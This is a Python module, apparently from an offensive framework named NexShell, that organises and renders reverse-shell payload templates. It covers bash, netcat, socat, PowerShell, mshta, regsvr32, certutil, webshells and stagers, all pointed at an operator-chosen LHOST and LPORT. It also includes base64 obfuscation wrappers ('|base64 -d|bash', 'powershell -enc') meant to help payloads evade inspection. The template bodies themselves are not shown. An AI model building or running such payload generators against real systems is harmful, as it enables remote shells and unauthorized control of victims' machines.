#!/usr/bin/env python3
"""
NexShell — Payload Library
Static payload templates stored as files.
All payloads are generated dynamically from templates via PayloadLibrary.

Template integrity
------------------
Templates are the last mile of an engagement: a modified template silently
changes what runs on the target (a swapped ``LHOST``, an extra command, a
different port). ``MANIFEST.json`` pins a SHA-256 digest per template and a
signature when the operator key is available.

``NEXSHELL_PAYLOAD_INTEGRITY`` selects the policy:

    off      — never check (legacy)
    warn     — check and log mismatches, still render (default)
    enforce  — refuse to render a template that does not match

Write or refresh the manifest with:

    python -m core.integrity sign payloads --recursive --patterns '*' \
        --output MANIFEST.json
"""

import os
import base64
import hashlib
import logging
import platform
import re
from pathlib import Path
from typing import Optional

logger = logging.getLogger('nexshell.payloads')

# ── Payload directory ─────────────────────────────────────────────────────────
PAYLOAD_DIR = Path(__file__).parent

#: Manifest filename inside :data:`PAYLOAD_DIR`.
MANIFEST_FILE = 'MANIFEST.json'

#: Template types that get digested (binaries are operator-supplied).
TEMPLATE_GLOBS = (
    '*.py', '*.sh', '*.ps1', '*.php', '*.asp', '*.aspx', '*.jsp',
    '*.rb', '*.pl', '*.lua', '*.go', '*.txt', '*.sct', '*.vbs',
)

INTEGRITY_ENV = 'NEXSHELL_PAYLOAD_INTEGRITY'


# ══════════════════════════════════════════════════════════════════════════════
#  PAYLOAD LIBRARY  — dynamic template resolver
# ══════════════════════════════════════════════════════════════════════════════

class PayloadLibrary:
    """
    Resolve, render, and manage payload templates.
    Templates use {LHOST} and {LPORT} as placeholders.
    """

    TEMPLATES = {
        # ── Linux / Unix ───────────────────────────────────────────────────
        'bash':           str(PAYLOAD_DIR / 'linux' / 'bash_tcp.sh'),
        'bash_196':       str(PAYLOAD_DIR / 'linux' / 'bash_196.sh'),
        'mkfifo':         str(PAYLOAD_DIR / 'linux' / 'mkfifo.sh'),
        'python3':        str(PAYLOAD_DIR / 'linux' / 'python3_tcp.py'),
        'python2':        str(PAYLOAD_DIR / 'linux' / 'python2_tcp.py'),
        'perl':           str(PAYLOAD_DIR / 'linux' / 'perl_tcp.pl'),
        'ruby':           str(PAYLOAD_DIR / 'linux' / 'ruby_tcp.rb'),
        'php':            str(PAYLOAD_DIR / 'linux' / 'php_tcp.php'),
        'nc_e':           str(PAYLOAD_DIR / 'linux' / 'nc_e.sh'),
        'busybox':        str(PAYLOAD_DIR / 'linux' / 'busybox_nc.sh'),
        'socat':          str(PAYLOAD_DIR / 'linux' / 'socat.sh'),
        'awk':            str(PAYLOAD_DIR / 'linux' / 'awk.sh'),
        'lua':            str(PAYLOAD_DIR / 'linux' / 'lua_tcp.lua'),
        'golang':         str(PAYLOAD_DIR / 'linux' / 'golang.go'),
        'curl_sh':        str(PAYLOAD_DIR / 'linux' / 'curl_sh.sh'),
        # ── Windows ───────────────────────────────────────────────────────
        'powershell':     str(PAYLOAD_DIR / 'windows' / 'powershell_b64.ps1'),
        'ps_b64':         str(PAYLOAD_DIR / 'windows' / 'powershell_b64.ps1'),
        'mshta':          str(PAYLOAD_DIR / 'windows' / 'mshta_vbs.txt'),
        'wmic':           str(PAYLOAD_DIR / 'windows' / 'wmic_ps.txt'),
        'conptyshell':    str(PAYLOAD_DIR / 'windows' / 'conptyshell.ps1'),
        'regsvr32':       str(PAYLOAD_DIR / 'windows' / 'regsvr32.sct'),
        'certutil':       str(PAYLOAD_DIR / 'windows' / 'certutil_dl.txt'),
        'bitsadmin':      str(PAYLOAD_DIR / 'windows' / 'bitsadmin_dl.txt'),
        # ── Web ────────────────────────────────────────────────────────────
        'php_system':     str(PAYLOAD_DIR / 'web' / 'php_system.php'),
        'php_exec':       str(PAYLOAD_DIR / 'web' / 'php_exec.php'),
        'asp_classic':    str(PAYLOAD_DIR / 'web' / 'classic.asp'),
        'aspx':           str(PAYLOAD_DIR / 'web' / 'webshell.aspx'),
        'jsp':            str(PAYLOAD_DIR / 'web' / 'webshell.jsp'),
        # ── Staged ────────────────────────────────────────────────────────
        'stager_linux':   str(PAYLOAD_DIR / 'staged' / 'stager_linux.sh'),
        'stager_windows': str(PAYLOAD_DIR / 'staged' / 'stager_windows.ps1'),
    }

    @classmethod
    def _load_manifest(cls):
        """Load the payload manifest, or None when there is none."""
        try:
            from core import integrity
            return integrity.load_manifest(PAYLOAD_DIR, MANIFEST_FILE)
        except Exception as exc:
            logger.error("[payloads] manifest unreadable: %s", exc)
            return None

    @classmethod
    def verify(cls) -> list:
        """Verify every template against ``MANIFEST.json`` (report only).

        The public key must be passed explicitly: a signed manifest cannot be
        checked without it, and the default path (operator key, then the
        repository trust key) is resolved here so a fresh checkout verifies.
        """
        try:
            from core import integrity
        except ImportError:                       # core unavailable — no gate
            return []
        try:
            public_key = integrity.load_public_key()
        except Exception:
            public_key = None
        results = integrity.verify_directory(
            PAYLOAD_DIR, TEMPLATE_GLOBS,
            public_key=public_key,
            manifest=cls._load_manifest(), recursive=True,
        )
        return [result.as_dict() for result in results]

    @classmethod
    def _check_template(cls, path: str) -> str:
        """Return ``ok`` / ``warn`` / ``block`` for a template file."""
        try:
            from core import integrity
        except ImportError:
            return 'ok'

        mode = integrity.resolve_mode(None, env_var=INTEGRITY_ENV)
        if mode == 'off':
            return 'ok'

        manifest = cls._load_manifest()
        if manifest is None:
            if mode == 'enforce':
                logger.error(
                    "[payloads] enforcement is ON but %s has no manifest — "
                    "refusing to render. Run: python -m core.integrity sign "
                    "%s --recursive --patterns '*' --output %s",
                    PAYLOAD_DIR, PAYLOAD_DIR, MANIFEST_FILE,
                )
                return 'block'
            return 'ok'

        target = Path(path)
        # The manifest is recursive, so entries are keyed by their path
        # relative to the payload root (e.g. "linux/demo.sh").
        try:
            key = target.resolve().relative_to(Path(PAYLOAD_DIR).resolve()).as_posix()
        except ValueError:
            key = target.name
        try:
            public_key = integrity.load_public_key()
        except Exception:
            public_key = None
        result = integrity.verify_file(
            target, manifest, public_key, key=key,
        )
        if result.trusted:
            return 'ok'
        if mode == 'enforce':
            logger.error("[payloads] REFUSED %s: %s (%s)",
                         target.name, result.status, result.detail)
            return 'block'
        logger.warning("[payloads] untrusted template %s: %s (%s) — "
                       "rendering anyway (integrity mode: warn)",
                       target.name, result.status, result.detail)
        return 'warn'

    #: Hostnames, IPv4 and IPv6 literals only — the value is interpolated into
    #: generated shell/PowerShell, so a quote or a metacharacter would break
    #: (or inject into) the payload.
    _HOST_RE = re.compile(r'^[A-Za-z0-9](?:[A-Za-z0-9.\-:]|\[[0-9a-fA-F:]\]){0,254}$')

    @classmethod
    def _validate_targets(cls, lhost: str, lport) -> bool:
        if not isinstance(lhost, str) or not cls._HOST_RE.match(lhost):
            logger.error("[payloads] refusing invalid LHOST %r", lhost)
            return False
        try:
            port = int(lport)
        except (TypeError, ValueError):
            logger.error("[payloads] refusing invalid LPORT %r", lport)
            return False
        if not 1 <= port <= 65535:
            logger.error("[payloads] refusing out-of-range LPORT %r", lport)
            return False
        return True

    @classmethod
    def render(cls, name: str, lhost: str, lport: int,
               obfuscate: bool = False) -> Optional[str]:
        """Read template file, substitute {LHOST}/{LPORT}, return result."""
        path = cls.TEMPLATES.get(name)
        if not path or not os.path.isfile(path):
            return None
        if not cls._validate_targets(lhost, lport):
            return None
        if cls._check_template(path) == 'block':
            return None
        try:
            tmpl = Path(path).read_text(encoding='utf-8')
            result = tmpl.replace('{LHOST}', lhost).replace('{LPORT}', str(int(lport)))
            if obfuscate and name.startswith('bash'):
                result = f"echo {base64.b64encode(result.encode()).decode()}|base64 -d|bash"
            elif obfuscate and 'powershell' in name:
                enc = base64.b64encode(result.encode('utf-16-le')).decode()
                result = f"powershell -enc {enc}"
            return result
        except Exception:
            return None

    @classmethod
    def list_all(cls) -> dict:
        """Return all available payloads grouped by category."""
        groups = {'linux': [], 'windows': [], 'web': [], 'staged': []}
        for name, path in cls.TEMPLATES.items():
            for cat in groups:
                if f'/{cat}/' in path.replace('\\', '/'):
                    groups[cat].append(name)
                    break
        return groups

    @classmethod
    def checksum(cls, name: str, algorithm: str = 'sha256') -> Optional[str]:
        """Cryptographic checksum of the raw template file (SHA-256 by default)."""
        path = cls.TEMPLATES.get(name)
        if not path or not os.path.isfile(path):
            return None
        digest = hashlib.new(algorithm)
        digest.update(Path(path).read_bytes())
        return digest.hexdigest()
